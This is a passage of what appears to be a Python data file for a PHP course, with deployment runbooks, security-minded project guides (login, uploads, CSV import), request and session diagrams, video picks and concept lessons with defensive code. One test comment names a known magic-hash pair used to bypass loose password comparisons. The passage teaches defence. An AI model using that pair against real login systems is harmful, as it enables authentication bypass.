   "code": r"""opcache.validate_timestamps=0     ; the right production setting
opcache.memory_consumption=256

systemctl reload php8.3-fpm       ; graceful: workers finish, then restart
php -r 'var_dump(opcache_get_status()["opcache_enabled"]);'"""},
  {"step": "Serve: a pool sized from memory, with a slow log for the next incident",
   "code": r"""pm = dynamic
pm.max_children = 50              ; (4096 - 1024) / 50MB per worker
request_terminate_timeout = 30s
request_slowlog_timeout = 3s
slowlog = /var/log/php-fpm/slow.log"""},
  {"step": "State: sessions and queues outside the process, because nothing survives a request",
   "code": r"""session.save_handler = redis
session.save_path = "tcp://redis:6379?database=1"
session.cookie_httponly = 1
session.cookie_secure = 1

# cron drains the queue, one worker per core, with a timeout
*/1 * * * * cd /srv/app/current && php bin/worker.php --max-time=50"""},
  {"step": "Observe: errors to a log, requests with an id, and one endpoint that says the app can serve",
   "code": r"""log_errors = On
display_errors = Off
error_log = /var/log/php/error.log

// /healthz.php
$pdo->query("select 1");
echo json_encode(["ok" => true, "commit" => trim(file_get_contents("/srv/app/REVISION"))]);"""},
  {"step": "Roll back: the previous release directory is still there",
   "code": r"""ln -sfn /srv/releases/20261227-0900 /srv/app/current
systemctl reload php8.3-fpm
# 20 seconds, no rebuild, and the REVISION file tells you what is live"""},
 ],
 "failures": [
  {"what": "A deploy changes a template and nothing on the site changes, then a rollback also changes nothing",
   "why": "opcache.validate_timestamps is off, which is correct for production, so PHP keeps serving bytecode compiled from the old files. The symlink points at the new release and the file on disk is new, so every check short of the browser says the deploy worked.",
   "fix": "Reload PHP-FPM as part of the deploy, or call opcache_reset from a deploy hook, and expose the git revision at /healthz so the browser can prove which code is live."},
  {"what": "502s for a few minutes under a traffic spike, with the database and CPU both healthy",
   "why": "Every FPM worker was busy, so the FastCGI socket had no one to accept the connection. The queue built up in nginx, which gives up after its own timeout and returns 502. The slow log shows one endpoint taking seconds per request, usually an unindexed query or an external API call without a timeout.",
   "fix": "Index the query that the slow log names, put a timeout on every outbound call, and size pm.max_children from memory divided by worker size. Add the pool status page and alert on max children reached instead of waiting for users to report 502s."},
  {"what": "The server fills its disk overnight and PHP starts failing with unable to write session data",
   "why": "Sessions were left in /tmp with a garbage collector that only runs probabilistically, and the error log grew without rotation. Both are on the same partition as the application, so a busy night fills it and the next write fails, which surfaces as random logouts and 500s.",
   "fix": "Move sessions to Redis or a dedicated volume, set logrotate on the PHP and nginx logs, alert on disk above 80 percent, and keep the application directory on a partition it cannot fill from logs."},
 ],
 "question": "A deploy goes out and nothing changes in the browser, while the file on disk is definitely new. What are the three things you check, in order, and how do you make the next deploy prove which code is live?",
}, {
  "title": "A WordPress and Laravel estate on one box",
  "context": "A small agency runs a dozen client sites on two servers: some WordPress, some Laravel, all behind nginx with one PHP-FPM pool each. The deploy is a git pull plus a script, and the failure modes are shared hosting failure modes at a smaller scale: one site's traffic spike is every site's outage, and one site's bad plugin is everyone's error log.",
  "flow": [
   {"step": "Separate the pools: each site gets its own FPM pool, user and memory budget",
    "code": r"""[client-a]
 user = clienta
 listen = /run/php/client-a.sock
 pm = dynamic
 pm.max_children = 10
 php_admin_value[memory_limit] = 256M
 php_admin_value[open_basedir] = /srv/client-a:/tmp"""},
   {"step": "Deploy: pull, install, clear the framework cache, reload only that pool",
    "code": r"""cd /srv/client-a && git pull --ff-only
 composer install --no-dev --optimize-autoloader
 php artisan migrate --force && php artisan optimize
 systemctl reload php8.3-fpm     # reloads every pool, not just one"""},
   {"step": "Isolate the blast radius: nginx timeouts and a rate limit per site",
    "code": r"""limit_req_zone $binary_remote_addr zone=clienta:10m rate=20r/s;
 location ~ \.php$ { limit_req zone=clienta burst=40 nodelay;
   fastcgi_read_timeout 30s; fastcgi_pass unix:/run/php/client-a.sock; }"""},
   {"step": "Watch per site, because one log for twelve sites answers nothing",
    "code": r"""# nginx: one access and error log per server block
 access_log /var/log/nginx/client-a.access.log;
 error_log  /var/log/nginx/client-a.error.log warn;"""},
   {"step": "Back up the databases and the uploads, and test a restore once a quarter",
    "code": r"""mysqldump --single-transaction clienta | gzip > /backups/clienta-$(date +%F).sql.gz
 tar czf /backups/clienta-uploads-$(date +%F).tar.gz /srv/client-a/public/uploads"""},
  ],
  "failures": [
   {"what": "One client's marketing email lands and every other site on the box returns 502",
    "why": "All twelve sites shared a single FPM pool with pm.max_children = 20, so the traffic spike consumed every worker and the other sites queued behind it until nginx gave up.",
    "fix": "One pool per site with its own max_children and memory limit, so a spike is contained, and a per-site rate limit at nginx so the spike is shaped before it reaches PHP."},
   {"what": "A Laravel deploy appears to work but the client still sees the old page, and a rollback changes nothing either",
    "why": "The framework cache and opcache were built from the previous release, and the deploy script pulled the code without running optimize or reloading FPM.",
    "fix": "php artisan optimize and a pool reload as the last two steps of the deploy, and a /healthz that returns the git revision so the browser can prove which code is live."},
   {"what": "One site fills the disk with a plugin's debug log and every site starts failing to write sessions",
    "why": "All sites wrote sessions and logs to the same /tmp and the same partition, and nothing rotated the plugin's log. A shared resource turned one site's bug into an estate wide outage.",
    "fix": "Per site log directories with logrotate, sessions in Redis or a per site directory, an alert at 80 percent disk, and a separate partition for the databases."},
  ],
  "question": "Twelve client sites share two servers. One of them is compromised. What in your setup decides how much of the rest goes with it, and what would you fix first?",
 }
]

PROJECTS = [
 {"title": "A login system with four defences you can demonstrate",
  "brief": "Email and password login, built so that a reviewer can attack it four ways and watch each attack fail: a guessed password, a replayed session id, a forged form post, and a leaked password hash.",
  "time": "A weekend",
  "stack": "PHP 8.3, PDO and MySQL or SQLite, no framework required",
  "steps": [
   {"text": "Store passwords with password_hash and verify with password_verify, and plan the upgrade path on day one.",
    "code": r"""$hash = password_hash($plain, PASSWORD_DEFAULT);
// on login
if (password_verify($plain, $row["password_hash"])) {
    if (password_needs_rehash($row["password_hash"], PASSWORD_DEFAULT)) {
        // rehash and store
    }
}"""},
   {"text": "Regenerate the session id on login, and set the cookie flags.",
    "code": r"""session_set_cookie_params(["httponly" => true, "secure" => true, "samesite" => "Lax"]);
session_start();
session_regenerate_id(true);
$_SESSION["user_id"] = $row["id"];"""},
   {"text": "Add a CSRF token per session and check it on every state changing POST.",
    "code": r"""$_SESSION["csrf"] ??= bin2hex(random_bytes(32));
// in the form
echo '<input type="hidden" name="csrf" value="' . e($_SESSION["csrf"]) . '">';
// on submit
if (!hash_equals($_SESSION["csrf"], $_POST["csrf"] ?? "")) { http_response_code(419); exit; }"""},
   {"text": "Rate limit by email and by IP, so guessing costs something.",
    "code": r"""$key = "login:" . strtolower($email) . ":" . $ip;
if ((int) $redis->incr($key) === 1) { $redis->expire($key, 900); }
if ((int) $redis->get($key) > 5) { http_response_code(429); exit; }"""},
   {"text": "Write the four attacks as tests, including the magic hash pair.",
    "code": r"""// 1. wrong password: 401 and no session
// 2. old session id after login: no longer valid
// 3. POST without csrf: 419
// 4. password "QNKCDZO" against hash of "240610708": rejected"""}],
  "done": ["Four attack tests pass, and each one fails if you remove the defence it targets.",
           "The password column contains a 60 character hash, never an md5.",
           "The session cookie shows HttpOnly, Secure and SameSite in the browser devtools.",
           "A sixth login attempt in fifteen minutes returns 429."],
  "learn": "That authentication is four separate mechanisms, and that each one is proved by an attack you can run in a test rather than by a comment that says it is secure."},
 {"title": "An upload endpoint that cannot be weaponised",
  "brief": "Accept a product photo, store it outside the web root, serve it through a script that sets the content type, and make the endpoint survive 40 concurrent 6MB uploads on a 1GB box.",
  "time": "A weekend",
  "stack": "PHP 8.3, nginx, the GD or Imagick extension, a filesystem or S3",
  "steps": [
   {"text": "Validate in the order that costs the least: error code, size, then the detected type from the file header.",
    "code": r"""if ($f["error"] !== UPLOAD_ERR_OK) { http_response_code(400); exit; }
if ($f["size"] > 8 * 1024 * 1024) { http_response_code(413); exit; }
$info = getimagesize($f["tmp_name"]);
$allowed = [IMAGETYPE_JPEG => "jpg", IMAGETYPE_PNG => "png", IMAGETYPE_WEBP => "webp"];
if (!$info || !isset($allowed[$info[2]])) { http_response_code(415); exit; }"""},
   {"text": "Store with a generated name outside the document root, and record the row in the database.",
    "code": r"""$name = bin2hex(random_bytes(16)) . "." . $allowed[$info[2]];
move_uploaded_file($f["tmp_name"], "/srv/uploads/" . $name);
$stmt = $pdo->prepare("INSERT INTO images (product_id, path, mime) VALUES (?,?,?)");
$stmt->execute([$productId, $name, image_type_to_mime_type($info[2])]);"""},
   {"text": "Serve it through a script that sets the type, instead of letting the web server guess.",
    "code": r"""$row = $pdo->prepare("SELECT path, mime FROM images WHERE id = ?");
$row->execute([$id]); $img = $row->fetch();
header("Content-Type: " . $img["mime"]);
header("X-Content-Type-Options: nosniff");
readfile("/srv/uploads/" . basename($img["path"]));"""},
   {"text": "Resize on write so a 6MB phone photo does not become a 6MB page load.",
    "code": r"""$src = imagecreatefromstring(file_get_contents($path));  // in a worker, not a request
$thumb = imagescale($src, 800);
imagejpeg($thumb, $path . ".800.jpg", 82);"""},
   {"text": "Prove it: 40 concurrent uploads, memory flat, no 500s, and a PHP file that was renamed to .jpg rejected.",
    "code": r"""ab -n 40 -c 40 -p photo.jpg -T image/jpeg https://staging/upload
# memory_limit 256M, peak RSS 290MB, zero 5xx"""}],
  "done": ["A PHP file sent with a .jpg name is rejected with 415 by getimagesize.",
           "Nothing uploaded is reachable at a URL that executes it.",
           "Forty concurrent 6MB uploads produce no 500s and flat memory.",
           "The served image carries a real Content-Type and nosniff."],
  "learn": "That upload security is about three things, not one: what the file is, where it lives, and how it is served. Get any of the three wrong and the other two do not save you."},
 {"title": "A CSV importer with a progress page",
  "brief": "Import 500,000 product rows from a CSV, run it outside the web request, show progress in the browser, and let it resume after being killed halfway.",
  "time": "Two weekends",
  "stack": "PHP 8.3 CLI, PDO, MySQL, a jobs table and a small HTML page",
  "steps": [
   {"text": "Create the job row first, so progress has somewhere to live.",
    "code": r"""CREATE TABLE import_jobs (
  id bigint AUTO_INCREMENT PRIMARY KEY,
  filename text NOT NULL, total_rows int, processed_rows int DEFAULT 0,
  status enum('queued','running','done','failed') DEFAULT 'queued',
  error text NULL, started_at datetime NULL, finished_at datetime NULL
);"""},
   {"text": "Stream the file with fgetcsv and batch the inserts, committing every 500 rows.",
    "code": r"""$fh = fopen($path, "rb");
fgetcsv($fh);                       // header
$batch = [];
while (($row = fgetcsv($fh)) !== false) {
    $batch[] = $row;
    if (count($batch) === 500) { flushBatch($pdo, $batch, $jobId); $batch = []; }
}
if ($batch) { flushBatch($pdo, $batch, $jobId); }"""},
   {"text": "Make the write idempotent with an upsert, so a restart cannot duplicate a row.",
    "code": r"""$sql = "INSERT INTO products (sku, name, price) VALUES (?,?,?)
        ON DUPLICATE KEY UPDATE name = VALUES(name), price = VALUES(price)";"""},
   {"text": "Run it from the CLI with a lock, so two imports cannot fight, and update progress per batch.",
    "code": r"""# php bin/import.php --job=42
$lock = fopen("/tmp/import.lock", "c");
if (!flock($lock, LOCK_EX | LOCK_NB)) { exit("already running\n"); }"""},
   {"text": "Poll from the browser instead of blocking the request.",
    "code": r"""header("Content-Type: application/json");
$stmt = $pdo->prepare("SELECT total_rows, processed_rows, status FROM import_jobs WHERE id = ?");
$stmt->execute([$jobId]); echo json_encode($stmt->fetch());
// {"total_rows":500000,"processed_rows":312500,"status":"running"}"""}],
  "done": ["Killing the CLI mid import and running it again leaves count(*) equal to count(distinct sku).",
           "The browser shows a percentage that advances, with no long running web request.",
           "Memory stays under 20MB regardless of file size.",
           "A second import started while one runs exits with a clear message instead of corrupting the first."],
  "learn": "That PHP's share nothing model pushes long work out of the request and into a CLI process with its own state, and that progress needs a table, not a global variable."},
]

INTERVIEW_KINDS = [
 "fundamentals", "fundamentals", "debugging", "fundamentals", "practical",
 "system design", "debugging", "practical", "practical", "system design",
]

DIAGRAMS = {
 "concept": {
  'How a request becomes code: nginx, PHP-FPM, and the lifecycle': {
   "svg": chain([{'t': 'Browser', 's': 'sends the request, keeps cookies, waits for bytes', 'f': 'fails here: the request never leaves because of a CSP or a mixed content block'}, {'t': 'nginx', 's': 'serves static files and forwards .php over FastCGI', 'f': 'fails here: client_max_body_size rejects a large POST with 413 before PHP sees it'}, {'t': 'FastCGI socket and queue', 's': 'holds requests until a worker is free', 'f': 'fails here: no free worker, so nginx returns 502 with Resource temporarily unavailable'}, {'t': 'PHP-FPM worker', 's': 'runs one request at a time, then becomes free', 'f': 'fails here: request_terminate_timeout kills it, and the user sees a 504'}, {'t': 'opcache and autoloader', 's': 'serve compiled bytecode and find classes on first use', 'f': 'fails here: a stale opcache serves old code, or a class is not in the map'}, {'t': 'Your script', 's': 'reads input, queries the database, writes a response', 'f': 'fails here: an uncaught exception or a fatal error, and the worker is recycled'}]),
   "caption": 'Six hops from a click to bytes, and the failure each one produces on the outside.',
   "steps": steps(('Browser', 'starts the request and holds the cookie that names a session', 'an HTTP request with headers and a body', 'a page that silently fails to load a script is usually a CSP header, not PHP: check the console before the server log'), ('nginx', 'decides whether this is a static file or something PHP must run', 'a FastCGI request over a unix socket, with the script path and the parameters', 'a body larger than client_max_body_size is rejected with 413 and PHP never runs, so the upload limit in php.ini looks irrelevant'), ('The socket queue', "buffers connections when every worker is busy, which is the pool's backlog", 'the next request, when a worker becomes free', 'when the backlog fills, nginx returns 502 immediately: that is capacity, not a crash, and the pool status page proves it'), ('PHP-FPM worker', 'runs exactly one request, from include to output, with nothing kept afterwards', 'the response body and headers back through FastCGI', 'a request that exceeds request_terminate_timeout is killed mid write, so the user gets a truncated response or a 504'), ('opcache and autoloader', 'hand the worker compiled bytecode and resolve class names to files', 'opcodes to execute, and a class definition per name', 'with validate_timestamps off, new files on disk are invisible until FPM reloads: the deploy looks like a no-op'), ('Your script', 'does the actual work and decides the status code', 'the response, or an exception that the handler turns into a 500', 'an uncaught Throwable is logged and the worker is recycled, which is why a fatal error shows as a 500 with nothing in the access log but a 200 byte body')),
  },
  'Sessions, cookies, and the file that serialises your users': {
   "svg": chain([{'t': 'Login response', 's': 'sets a session cookie with an id, flags and an expiry', 'f': 'fails here: no HttpOnly or Secure flag, so a script or a plain HTTP hop leaks the id'}, {'t': 'Second request', 's': 'sends the cookie back, and PHP looks up the session', 'f': 'fails here: the id was fixed before login and never regenerated'}, {'t': 'Session file lock', 's': 'one request holds the file exclusively for its whole life', 'f': 'fails here: a slow endpoint blocks every other tab of the same user'}, {'t': 'Session data', 's': 'user id, cart, flash messages, read and written as an array', 'f': 'fails here: an object in the session fails to unserialise after a deploy changes the class'}, {'t': 'session_write_close', 's': 'releases the lock and flushes the data', 'f': 'fails here: nobody calls it, so the lock is held until the script ends'}, {'t': 'Logout or expiry', 's': 'destroys the data server side and expires the cookie', 'f': 'fails here: the cookie is cleared but the server side session still exists and is still valid'}]),
   "caption": 'How one cookie becomes a lock on a file, and the six places a session goes wrong.',
   "steps": steps(('Login response', 'creates an id, stores the session server side and sends the id in a cookie', 'Set-Cookie with HttpOnly, Secure and SameSite', 'without HttpOnly any XSS reads the cookie, and without Secure it travels over the first plain HTTP request'), ('Second request', 'presents the cookie and PHP loads the matching session data', 'the session array, populated before your code runs', 'if the id was issued before login and never regenerated, an attacker who planted an id is now logged in as the user'), ('The lock', 'serialises concurrent requests that share a session id, by locking the session file', 'exclusive access for one request at a time', 'a slow AJAX endpoint holds the lock for eight seconds and every other tab waits, which looks like a slow server and is not'), ('Session data', 'holds whatever you put in it, serialised to disk or Redis', 'the array you read in the next request', 'storing an object means a class change after deploy can break unserialise, and the user is logged out with a warning in the log'), ('session_write_close', 'flushes changes and releases the lock early', 'a free session for the next request', 'forgetting it is the default, because most code never calls it, so the lock lasts until the response is finished'), ('Logout', 'should destroy the server side data, not only the cookie', 'an invalid id, so a copied cookie is useless', 'clearing the cookie alone leaves a valid session id that anyone who captured it can keep using')),
  },
 },
 "company": {},
}

VIDEOS = {
 "How a request becomes code: nginx, PHP-FPM, and the lifecycle": {
  "id": "lh4RnczaATI", "title": "How Nginx and PHP-FPM turn a web request into code",
  "channel": "Chris Fidao", "length": "7:08", "views": "8.9K",
  "why": "Seven minutes tracing one request from nginx through the FastCGI socket into a worker, which is the mental model the rest of this page builds on. It is a small channel at 8.9K views, and nothing bigger covers the socket hop this clearly.",
 },
 "Types, comparison, and the === rule": {
  "id": "_Zr84AeHECA", "title": "Exploiting PHP Type Juggling Vulnerabilities",
  "channel": "Vickie Li Dev", "length": "4:27", "views": "6.1K",
  "why": "Four minutes showing what a loose comparison actually lets an attacker do, with the magic hash demonstrated rather than described. A small channel at 6.1K, and the only short video that ties the operator to the exploit.",
 },
 "Arrays, which are ordered hash maps": {
  "id": "C8ZFLq24g_A", "title": "PHP Array Data Type - Indexed, Associative and Multi-Dimensional Arrays - Full PHP 8 Tutorial",
  "channel": "Program With Gio", "length": "16:52", "views": "111K",
  "why": "Covers all three shapes on a real PHP 8 install, including the key casting that surprises people, and it is the most watched PHP 8 specific treatment of arrays.",
 },
 "Output escaping, and the XSS you ship without noticing": {
  "id": "pc0V9hJpE54", "title": "Prevent XSS Attacks. Escape Strings in PHP",
  "channel": "John Morris", "length": "14:11", "views": "37K",
  "why": "Shows a stored payload firing and then escaping it with htmlspecialchars, which is the demonstration this concept needs. It is 11 years old and the flags it uses are dated, so take the principle and use ENT_QUOTES with an explicit UTF-8.",
 },
 "Namespaces, Composer, and the autoloader": {
  "id": "xWgtKALpx9E", "title": "How to Autoload PHP Files and Classes (PSR-4) - PHP Composer Tutorial",
  "channel": "dcode", "length": "6:41", "views": "59K",
  "why": "Builds a PSR-4 map from an empty directory and shows the class not found error when the namespace and the path disagree. The most viewed walkthrough of the exact mapping Composer generates.",
 },
 "Errors, exceptions, and what kills a request": {
  "id": "rQntgj7yink", "title": "PHP Error Handling and Error Handlers - Full PHP 8 Tutorial",
  "channel": "Program With Gio", "length": "7:30", "views": "59K",
  "why": "Covers error_reporting, set_error_handler and the difference between an error and an exception on a PHP 8 install, which most videos still explain with PHP 5 behaviour.",
 },
 "Sessions, cookies, and the file that serialises your users": {
  "id": "JXKQmIpjRTk", "title": "PHP $_SESSION explained",
  "channel": "Bro Code", "length": "11:51", "views": "60K",
  "why": "Eleven minutes on the cookie, the server side data and the login flow, with the browser devtools open so you see the id arrive. It does not cover the file lock, which the diagram on this page does.",
 },
 "PDO, prepared statements, and the transaction you forgot": {
  "id": "wcD5HlEHrnc", "title": "PHP PDO Tutorial Part 1 - Prepared Statements - SQL Injection - Full PHP 8 Tutorial",
  "channel": "Program With Gio", "length": "25:19", "views": "53K",
  "why": "Sets up PDO with the three attributes that matter, then runs the injection attack and fixes it with a prepared statement in the same video. Dani Krossing has more views on the same topic, and no attack demo.",
 },
}
C = []

C.append({
 "name": "Objects, cloning and magic methods",
 "lang": "php",
 "body": "Objects are handles: assigning one to another variable copies the handle, not the object, so two variables point at the same instance and a change through either is visible through both. Arrays are value types and copy on assignment, which is why the same code behaves differently one line apart. Cloning makes a shallow copy: the properties are duplicated, but any object a property points at is still shared, so a clone of an order that holds a customer object points at the same customer. Define __clone when the copy has to be independent, and clone the nested objects there. The magic methods are the other half of the object model: __get and __set for computed or virtual properties, __isset alongside them because isset on an inaccessible property calls it, __toString for a safe string form, __invoke to make an object callable, and __serialize and __unserialize for controlled persistence. Readonly properties, constructor promotion and enums cover most of what used to need boilerplate. The mistake people make is relying on __get to hide an uninitialised property, which turns a typo into a null instead of an error and hides a bug the type system would have caught.",
 "code": """<?php
declare(strict_types=1);

final class Customer
{
    public function __construct(public readonly string $email)
    {
    }
}

final class Order
{
    public array $lines = [];

    public function __construct(
        public readonly string $id,
        public Customer $customer,
        public readonly \DateTimeImmutable $placedAt,
    ) {
    }

    // a shallow clone would share the customer object; clone it to get a real copy
    public function __clone(): void
    {
        $this->customer = clone $this->customer;
        $this->lines = array_map(static fn (array $line): array => $line, $this->lines);
    }

    public function __get(string $name): mixed
    {
        if ($name === "total") {
            return array_sum(array_column($this->lines, "amount"));
        }
        throw new \LogicException("no such property: {$name}");
    }

    public function __isset(string $name): bool
    {
        return $name === "total";
    }

    public function __toString(): string
    {
        return "Order {$this->id} for {$this->customer->email}";
    }
}

$order = new Order("o-1", new Customer("a@example.com"), new \DateTimeImmutable("2026-03-01T09:00:00Z"));
$order->lines = [["sku" => "s-1", "amount" => 4200], ["sku" => "s-2", "amount" => 800]];

$copy = clone $order;
$copy->customer = new Customer("b@example.com");

echo $order, PHP_EOL;              // Order o-1 for a@example.com
echo $copy, PHP_EOL;               // Order o-1 for b@example.com
echo $order->total, PHP_EOL;       // 5000
var_dump(isset($order->total), isset($order->missing));   // true, false

// objects are handles: this does not copy the order
$alias = $order;
$alias->lines[] = ["sku" => "s-3", "amount" => 100];
echo count($order->lines), PHP_EOL;   // 3""",
})

C.append({
 "name": "CSRF protection",
 "lang": "php",
 "body": "Cross site request forgery works because the browser attaches cookies to requests the user did not intend, so any state changing endpoint that trusts a session cookie is forgeable from another site. The defence is a token the attacker cannot read: generate a random value per session, put it in the form, and compare it on the server with a timing safe function. Per session is the minimum, per form is stronger, and either way the token must be compared with hash_equals rather than the equality operator, because a comparison that returns early leaks the prefix and turns a guess into a search. SameSite cookies help a great deal and are not a substitute: Lax still allows top level GET navigation, and a browser or proxy that ignores the attribute leaves you exposed, so the token stays. Rotate the token on login to bind it to the authenticated session, and reject any state change that arrives as a GET, because a GET can be triggered by an image tag. Then the operational part: a token that is missing must fail closed, and an exception for the API endpoints has to be explicit, since a blanket exemption is how the one endpoint that mattered lost its protection. The mistake people make is adding the token to the form and forgetting to check it on the handler, or checking it only when the field is present.",
 "code": """<?php
declare(strict_types=1);

session_start();

function csrf_token(): string
{
    if (empty($_SESSION["csrf_token"])) {
        $_SESSION["csrf_token"] = bin2hex(random_bytes(32));
    }
    return $_SESSION["csrf_token"];
}

function csrf_field(): string
{
    return '<input type="hidden" name="csrf_token" value="'
        . htmlspecialchars(csrf_token(), ENT_QUOTES | ENT_SUBSTITUTE, "UTF-8") . '">';
}

function csrf_check(): void
{
    if ($_SERVER["REQUEST_METHOD"] !== "POST") {
        http_response_code(405);
        exit("method not allowed");
    }
    $supplied = $_POST["csrf_token"] ?? "";
    $stored = $_SESSION["csrf_token"] ?? "";
    if ($stored === "" || $supplied === "" || !hash_equals($stored, $supplied)) {
        http_response_code(403);
        exit("csrf check failed");
    }
}

// on login, bind a fresh token to the authenticated session
function csrf_rotate(): void
{
    $_SESSION["csrf_token"] = bin2hex(random_bytes(32));
}

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    csrf_check();
    $amount = filter_input(INPUT_POST, "amount", FILTER_VALIDATE_INT);
    if ($amount === false || $amount === null) {
        http_response_code(422);
        exit("invalid amount");
    }
    $_SESSION["pending_refund"] = $amount;
    csrf_rotate();                       // single use: the next form gets a new token
    header("Location: /refunds/confirm", true, 303);
    exit;
}
?>
<form method="post" action="/refunds">
  <?= csrf_field() ?>
  <input type="number" name="amount" min="1" required>
  <button type="submit">Request refund</button>
</form>""",
})

C.append({
 "name": "File uploads",
 "lang": "php",
 "body": "An uploaded file is untrusted input with a filename chosen by the attacker, and almost every upload vulnerability comes from trusting one of the two. Start with the limits: upload_max_filesize and post_max_size decide whether the request even arrives, and an oversized post shows up as an empty $_POST and $_FILES with no error, which looks like a broken form. Check the error code in $_FILES before anything else, since UPLOAD_ERR_NO_FILE and UPLOAD_ERR_INI_SIZE are the common ones. Then validate the content rather than the declared type: the browser supplied mime type is a claim, so detect with finfo from the actual bytes, and for images decode them, which rejects a PHP file with an image header. Generate the stored name yourself, never use the client's, because it can contain a path or a null byte, and store the file outside the webroot with the download served through a script that sets the content type. Confirm it is a real upload with is_uploaded_file and move it with move_uploaded_file, which refuses a path that was not an upload. Then the policy: a size cap, an extension allowlist, a per user quota, and a virus scan if the files are shared. The mistake people make is checking the extension only, then allowing a double extension or a .phtml that the web server executes.",
 "code": """<?php
declare(strict_types=1);

const MAX_BYTES = 5 * 1024 * 1024;
const ALLOWED = [
    "image/jpeg" => "jpg",
    "image/png"  => "png",
    "application/pdf" => "pdf",
];

function store_upload(array $file, string $storageDir): string
{
    if (($file["error"] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) {
        throw new RuntimeException("upload failed with code " . (string) ($file["error"] ?? "none"));
    }
    if ($file["size"] > MAX_BYTES) {
        throw new RuntimeException("file too large");
    }
    if (!is_uploaded_file($file["tmp_name"])) {
        throw new RuntimeException("not an uploaded file");
    }

    $finfo = new finfo(FILEINFO_MIME_TYPE);
    $mime = $finfo->file($file["tmp_name"]) ?: "";
    if (!isset(ALLOWED[$mime])) {
        throw new RuntimeException("type not allowed: " . $mime);
    }

    if (str_starts_with($mime, "image/")) {
        $image = @getimagesize($file["tmp_name"]);
        if ($image === false) {
            throw new RuntimeException("image does not decode");
        }
    }

    $name = bin2hex(random_bytes(16)) . "." . ALLOWED[$mime];
    $target = rtrim($storageDir, "/") . "/" . $name;
    if (!move_uploaded_file($file["tmp_name"], $target)) {
        throw new RuntimeException("could not move the upload");
    }
    chmod($target, 0640);
    return $name;
}

$dir = "/var/lib/app/uploads";             // outside the document root
try {
    $stored = store_upload($_FILES["receipt"] ?? [], $dir);
    header("Content-Type: application/json", true, 201);
    echo json_encode(["stored" => $stored, "download" => "/receipts/" . $stored]);
} catch (RuntimeException $e) {
    http_response_code(422);
    echo json_encode(["error" => $e->getMessage()]);
}""",
})

C.append({
 "name": "Traits, interfaces and inheritance",
 "lang": "php",
 "body": "An interface is a contract with no implementation, an abstract class is a partial implementation that expects subclasses, and a trait is a copy and paste that the engine performs at compile time. Use the interface for the type you depend on, so a class can implement several and a caller can type hint the contract. Use an abstract class only when subclasses genuinely share state and behaviour, because a class has one parent and that parent is now a commitment. Use a trait for behaviour that has no natural parent, logging or timestamping being the usual examples, and resolve collisions explicitly with insteadof and as, since two traits with the same method name is a fatal error rather than a silent choice. Traits cannot be type hinted as a type, they are not part of the class's public identity, and a trait that needs properties or constructor arguments couples itself to every class that uses it, which is where trait use usually goes wrong. Prefer composition: injecting a collaborator is easier to test and to replace than inheriting behaviour. The mistake people make is building a deep hierarchy for code reuse, then discovering that the one class that needs a slightly different behaviour has to override three methods to get it.",
 "code": """<?php
declare(strict_types=1);

interface Notifier
{
    public function send(string $to, string $body): bool;
}

abstract class BaseNotifier implements Notifier
{
    public function __construct(protected readonly string $from)
    {
    }

    abstract protected function transport(): string;

    public function send(string $to, string $body): bool
    {
        if (!filter_var($to, FILTER_VALIDATE_EMAIL)) {
            return false;
        }
        return $this->deliver($to, $body);
    }

    abstract protected function deliver(string $to, string $body): bool;
}

trait LogsSends
{
    public function logSend(string $to): void
    {
        error_log($this->transport() . " -> " . $to);
    }
}

final class SmtpNotifier extends BaseNotifier
{
    use LogsSends;

    protected function transport(): string
    {
        return "smtp";
    }

    protected function deliver(string $to, string $body): bool
    {
        $this->logSend($to);
        return true;              // the transport call would go here
    }
}

final class SesNotifier extends BaseNotifier
{
    use LogsSends {
        logSend as private logSesSend;
    }

    protected function transport(): string
    {
        return "ses";
    }

    protected function deliver(string $to, string $body): bool
    {
        $this->logSesSend($to);
        return true;
    }
}

function notify(Notifier $notifier, string $to, string $body): bool
{
    return $notifier->send($to, $body);
}

var_dump(notify(new SmtpNotifier("noreply@example.com"), "a@example.com", "hi"));
var_dump(notify(new SesNotifier("noreply@example.com"), "not-an-email", "hi"));""",
})

C.append({
 "name": "Generators",
 "lang": "php",
 "body": "A generator is a function that yields values instead of returning them, and the engine suspends it between yields, so you can iterate over a sequence that never exists in memory at once. That is the whole reason to use one: reading a million row CSV, walking a large result set, or producing an infinite sequence, with constant memory rather than an array that grows with the input. The syntax hides the state machine, and the two way channel is the part people miss: send passes a value back into the generator at its current yield, and getReturn gives the value of the final return once iteration is complete. Keys matter too, since a generator yields key value pairs, so a duplicate key overwrites when you collapse it with iterator_to_array unless you pass preserve_keys false. A generator is single use and cannot be rewound, so a second foreach over the same object throws, and a function that needs to iterate twice should return a fresh generator each time. Errors propagate at the yield point, so a try around the foreach catches an exception thrown inside. The mistake people make is wrapping a generator in an array to get the count, which materialises the entire sequence and removes the only advantage it had.",
 "code": """<?php
declare(strict_types=1);

// constant memory: the file is never loaded whole
function readCsv(string $path): Generator
{
    $handle = fopen($path, "r");
    if ($handle === false) {
        throw new RuntimeException("cannot open " . $path);
    }
    try {
        $header = fgetcsv($handle);
        if ($header === false) {
            return;
        }
        while (($row = fgetcsv($handle)) !== false) {
            if (count($row) !== count($header)) {
                continue;
            }
            yield array_combine($header, $row);
        }
    } finally {
        fclose($handle);          // runs even if the caller breaks out of the loop
    }
}

// a pipeline: each stage is lazy, nothing is buffered between them
function onlyPaid(iterable $rows): Generator
{
    foreach ($rows as $row) {
        if (($row["status"] ?? "") === "paid") {
            yield $row;
        }
    }
}

function withTotals(iterable $rows): Generator
{
    foreach ($rows as $row) {
        $row["total_cents"] = (int) $row["amount"] * 100;
        yield $row["order_id"] => $row;
    }
}

// a generator that takes values back in, and returns a result at the end
function runningTotal(): Generator
{
    $total = 0;
    while (true) {
        $amount = yield $total;
        if ($amount === null) {
            return $total;
        }
        $total += $amount;
    }
}

file_put_contents("/tmp/orders.csv", "order_id,status,amount\no-1,paid,42\no-2,new,10\no-3,paid,7\n");

$sum = 0;
foreach (withTotals(onlyPaid(readCsv("/tmp/orders.csv"))) as $orderId => $row) {
    $sum += $row["total_cents"];
    echo $orderId, " ", $row["total_cents"], PHP_EOL;
}
echo "total ", $sum, PHP_EOL;                 // 4900

$running = runningTotal();
foreach ([100, 250, 50] as $amount) {
    $running->send($amount);
}
$running->send(null);
echo "running total ", $running->getReturn(), PHP_EOL;   // 400""",
})

C.append({
 "name": "Dates and timezones",
 "lang": "php",
